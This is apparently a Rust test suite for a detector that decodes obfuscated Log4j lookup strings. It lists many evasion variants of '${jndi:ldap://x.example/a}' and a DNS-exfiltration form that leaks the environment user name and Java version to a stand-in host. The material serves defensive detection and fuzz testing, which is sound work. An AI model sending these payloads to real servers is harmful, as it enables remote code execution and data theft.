use super::resolve;

fn r(s: &str) -> String {
    resolve(s).unwrap_or_else(|| s.to_string())
}

#[test]
fn lookups_that_spell_out_text_resolve_to_it() {
    assert_eq!(r("${lower:j}"), "j");
    assert_eq!(r("${upper:j}"), "j");
    assert_eq!(r("${::-j}"), "j");
    assert_eq!(r("${env:nope:-j}"), "j");
    assert_eq!(r("${sys:no.such:-j}"), "j");
    assert_eq!(r("${k8s:k5:-nd}"), "nd");
    assert_eq!(r("${main:\\k5:-nd}"), "nd");
    assert_eq!(r("${date:'j'}"), "j");
    assert_eq!(r("${date:'jn''di'}"), "jn'di");
    assert_eq!(r("${::-:}"), ":");
    assert_eq!(r("${env:x:-:}"), ":");
    // empty lookups pad
    assert_eq!(r("j${::-}n${lower:}d${env:x:-}i${date:}"), "jndi");
    // Java's upper case of the dotless i and the long s
    assert_eq!(r("${upper:ı}${upper:ſ}"), "is");
    // nested defaults and cases
    assert_eq!(r("${env:a:-${env:b:-${lower:${upper:j}}}}"), "j");
}

#[test]
fn a_jndi_lookup_spelled_out_reads_as_one() {
    let want = "${jndi:ldap://x.example/a}";
    for v in [
        "${jndi:ldap://x.example/a}",
        "${${lower:j}ndi:ldap://x.example/a}",
        "${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://x.example/a}",
        "${${env:nope:-j}ndi${env:nope:-:}ldap://x.example/a}",
        "${j${k8s:k5:-nd}i:ldap://x.example/a}",
        "${j${main:\\k5:-nd}i${::-:}l${date:'d'}ap://x.example/a}",
        "${${date:'j'}${date:'n'}${date:'d'}${date:'i'}:ldap://x.example/a}",
        "${jn${date:}di${date:':'}ldap://x.example/a}",
        "${${upper:jndı}:ldap://x.example/a}",
        "${${lower:${lower:${lower:jndi}}}:${lower:ldap}://x.example/a}",
        "${ jndi :ldap://x.example/a}",
    ] {
        assert_eq!(r(v), want, "{v}");
    }
    // the environment's lookups pad when they are empty on the server
    for v in [
        "${j${sys:sun.cpu.isalist}ndi:ldap://x.example/a}",
        "${${env:unset}jn${hostname}di${ctx:x}:l${sys:x}dap://x.example/a}",
    ] {
        assert_eq!(r(v), want, "{v}");
    }
    // the name keeps what it can't resolve
    assert_eq!(
        r("${jndi:dns://${env:user}.${sys:java.version}.x.example}"),
        "${jndi:dns://${env:user}.${sys:java.version}.x.example}"
    );
    // a lookup inside a name that resolves to nothing still runs
    assert_eq!(r("${foo:${${::-j}ndi:rmi://x}}"), "${foo:${jndi:rmi://x}}");
}

#[test]
fn escapes_and_text_formed_by_lookups_resolve_on_a_second_pass() {
    // `$${` drops a `$`; the lookup in its default is read again
    assert_eq!(
        r("$${env:a:-${env:b:-$}{jndi:ldap://x/a}}}"),
        "${jndi:ldap://x/a}}"
    );
    assert!(r("${::-$}{jndi:ldap://x/a}").contains("${jndi:ldap://x/a}"));
    assert!(r("${:1337:-x$}{jndi:ldap://x/a}").contains("${jndi:ldap://x/a}"));
}

#[test]
fn other_placeholders_are_left_as_they_are() {
    assert_eq!(resolve("no lookup here {x} $ {y}"), None);
    assert_eq!(r("${home}/projects"), "${home}/projects");
    assert_eq!(r("${server.port:8080}"), "${server.port:8080}");
    assert_eq!(
        r("${db_host:-localhost}:${db_port:-5432}"),
        "localhost:5432"
    );
    assert_eq!(r("${{ secrets.token }}"), "${{ secrets.token }}");
    assert_eq!(r("${date:yyyy-mm-dd}"), "0000-00-00");
    // an unclosed lookup is text, and what follows it is still read
    assert_eq!(r("${a ${lower:x}"), "${a x");
    assert_eq!(r("${jndi"), "${jndi");
}

#[test]
fn text_left_as_it_is_without_resolving_is_what_resolving_gives() {
    use super::{inert, substitute_all};
    const TOKENS: [&str; 20] = [
        "$", "{", "}", ":", "-", "${", "$${", ":-", "jndi", "lower", "upper", "date", "j", "ndi",
        "x", "env:x", " ", "\u{a0}", "ı", "'",
    ];
    let mut x: u64 = 0x2545_F491_4F6C_DD1D;
    let mut next = |n: u64| {
        x ^= x << 13;
        x ^= x >> 7;
        x ^= x << 17;
        (x % n) as usize
    };
    let mut inert_seen = 0;
    for _ in 0..200_000 {
        let len = 1 + next(10);
        let s: String = (0..len)
            .map(|_| TOKENS[next(TOKENS.len() as u64)])
            .collect();
        if !s.contains("${") || !inert(&s) {
            continue;
        }
        inert_seen += 1;
        assert_eq!(substitute_all(&s, false), s, "{s:?}");
        assert!(!substitute_all(&s, true).contains("${jndi:"), "{s:?}");
    }
    assert!(inert_seen > 10_000, "{inert_seen}");
    for s in [
        "${ifs}",
        "a=${home}/x",
        "${server.port:8080}",
        "${jndi}",
        "${{ x }}",
    ] {
        assert!(inert(s), "{s}");
    }
    for s in [
        "${ jndi :x}",
        "${Lower:x}",
        "${a:-b}",
        "$${a}",
        "${a${b}}",
        "${a ${b}",
    ] {
        assert!(!inert(s), "{s}");
    }
}

#[test]
fn bounded() {
    // nested deeper than the bound: the innermost levels are left as text
    let deep = "${lower:".repeat(1000) + "j" + &"}".repeat(1000);
    assert!(r(&deep).contains("${lower:"));
    // more lookups than the bound: the rest are left as text
    assert!(r(&"${lower:j}".repeat(5000)).ends_with("${lower:j}"));
    // deep, many, unclosed, escaped, growing: a window's worth (8 KiB) of each is fast
    for v in [
        deep,
        "${::-a}".repeat(1200),
        "${".repeat(4000),
        "$${".repeat(2700),
        "${::-$}{".repeat(1000),
        "${upper:ﬃ}".repeat(700),
        "${::-".repeat(1600) + &"}".repeat(1600),
        "${::-$${::-".repeat(700) + &"}}".repeat(700),
    ] {
        let t = std::time::Instant::now();
        let _ = resolve(&v);
        let ms = t.elapsed().as_millis();
        assert!(ms < 300, "{ms} ms: {}", &v[..30]);
    }
}
